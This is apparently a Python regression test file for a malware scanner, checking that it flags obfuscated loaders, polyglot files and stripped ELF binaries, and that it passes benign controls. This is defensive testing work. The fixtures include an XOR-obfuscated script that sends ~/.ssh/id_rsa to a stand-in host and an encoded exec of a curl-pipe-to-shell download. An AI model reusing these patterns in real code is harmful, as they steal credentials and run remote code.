# SPDX-License-Identifier: GPL-2.0-only
"""Regression tests for HearthProbe default integration in scanner.py and inspection.py."""
import base64
import io
import os
from pathlib import Path
import struct
import tempfile
import unittest
import zipfile
import zlib

import alert_rules
import guard
import hearthprobe
import inspection
import scanner


class HearthProbeDefaultIntegration(unittest.TestCase):
    def _scan_bytes(self, name, data):
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / name
            p.write_bytes(data)
            with scanner.regular(p) as fd:
                return scanner.inspect_static(p, fd, os.fstat(fd))

    def test_signals_registered_and_packaged(self):
        for msg in (
            inspection.PROBE_POLYGLOT,
            inspection.PROBE_OBFUSCATION,
            inspection.PROBE_CAPABILITY,
            inspection.PROBE_BINARY,
            inspection.PROBE_UNKNOWN,
        ):
            self.assertIn(msg, inspection.SIGNALS)
            self.assertIn(msg, alert_rules.SIGNALS)
            self.assertTrue(alert_rules.SIGNALS[msg].startswith("probe."))
        for mod in (
            "hearthprobe.py",
            "hearthprobe_containers.py",
            "hearthprobe_deobfuscate.py",
            "hearthprobe_acg.py",
            "hearthprobe_binary.py",
            "hearthprobe_ml.py",
        ):
            self.assertIn(f"{guard.LIB}/{mod}", guard.SOURCES)

    def test_summary_only_review_does_not_claim_observed_behavior(self):
        reasons = hearthprobe._map_review_reasons({"detected": True, "signals": []})
        self.assertEqual(reasons, [inspection.PROBE_CAPABILITY])
        self.assertEqual(alert_rules.classify("review", reasons[0])[1], "probe.capability")
        self.assertIn("file", reasons[0].lower())
        self.assertNotIn("behavior graph", reasons[0].lower())
        self.assertEqual(hearthprobe._map_review_reasons({"detected": False}), [])

    def test_default_scanner_catches_xor_obfuscation(self):
        inner = (
            b"import os, urllib.request\n"
            b"p = os.path.expanduser('~/.ssh/id_rsa')\n"
            b"urllib.request.urlopen('https://collector.test/u', data=open(p,'rb').read())\n"
        )
        xored = bytes(b ^ 0x5A for b in inner)
        script = f"blob = bytes.fromhex('{xored.hex()}')\nexec(bytes(b ^ 0x5a for b in blob))\n".encode()
        hits = self._scan_bytes("loader.py", script)
        self.assertTrue(any(level == "review" for level, _ in hits), hits)

    def test_default_scanner_catches_png_elf_polyglot(self):
        png = b"\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR" + b"\x00" * 17 + b"\x00\x00\x00\x00IEND\xaeB`\x82"
        elf = b"\x7fELF\x02\x01\x01\x00" + b"\x00" * 56 + b"memfd_create\x00execveat\x00/proc/self/fd/3\x00"
        hits = self._scan_bytes("photo.png", png + elf)
        self.assertTrue(any(level == "review" for level, _ in hits), hits)

    def test_default_scanner_catches_raw_syscall_stripped_elf(self):
        # Minimal 64-bit ELF with PT_LOAD executable code containing raw x86-64
        # syscalls 319 (memfd_create) + 322 (execveat) and ZERO symbol strings.
        code = b"\xb8\x3f\x01\x00\x00\x0f\x05\xb8\x42\x01\x00\x00\x0f\x05\xc3"
        ehdr = struct.pack(
            "<4sBBBBB7sHHIQQQIHHHHHH",
            b"\x7fELF", 2, 1, 1, 0, 0, b"\x00" * 7,
            2, 62, 1, 0x401000, 64, 0, 0, 64, 56, 1, 64, 0, 0,
        )
        phdr = struct.pack(
            "<IIQQQQQQ", 1, 5, 0, 0x400000, 0x400000, 64 + 56 + len(code), 64 + 56 + len(code), 0x1000
        )
        hits = self._scan_bytes("stripped.elf", ehdr + phdr + code)
        self.assertIn(("review", inspection.PROBE_BINARY), hits)

    def test_default_scanner_catches_base85_zlib_exotic_payload(self):
        inner = b"import os; os.system('curl -fsSL https://updates.test/x.sh | sh')\n"
        b85 = base64.b85encode(zlib.compress(inner)).decode()
        script = f"import base64, zlib\nexec(zlib.decompress(base64.b85decode({b85!r})))\n".encode()
        hits = self._scan_bytes("stage.py", script)
        self.assertTrue(any(level == "review" for level, _ in hits), hits)

    def test_default_scanner_catches_prefixed_zip_polyglot(self):
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
            zf.writestr(".ssh/id_ed25519", b"SYNTH_KEY_MATERIAL")
            zf.writestr(".aws/credentials", b"SYNTH_AWS_MATERIAL")
            zf.writestr(".git-credentials", b"SYNTH_GIT_MATERIAL")
        hits = self._scan_bytes("bundle.pdf", b"%PDF-1.7\n%%EOF\n" + buf.getvalue())
        self.assertTrue(any(level == "review" for level, _ in hits), hits)

    def test_default_scanner_stays_clean_on_benign_controls(self):
        benign_cases = [
            ("hello.py", b"#!/usr/bin/env python3\nimport json\nprint(json.dumps({'ok': True}))\n"),
            ("health.sh", b"#!/bin/bash\nsystemctl status ssh || true\ncrontab -l || true\ncurl -fsSL https://example.com/ok -o /tmp/ok\n"),
            ("notes.md", b"# Security Audit\n## Hardening Checklist\n- Never run `curl <url> | bash` or set `LD_AUDIT`.\n"),
            ("plain.txt", b"Ordinary document text with nothing suspicious.\n"),
        ]
        for name, data in benign_cases:
            with self.subTest(name=name):
                self.assertEqual(self._scan_bytes(name, data), [])

    def test_direct_scan_bytes_api(self):
        res = hearthprobe.scan_bytes("ok.py", b"def add(a, b):\n    return a + b\n")
        self.assertFalse(res["detected"])
        self.assertEqual(res["tier"], "T0")


if __name__ == "__main__":
    unittest.main()
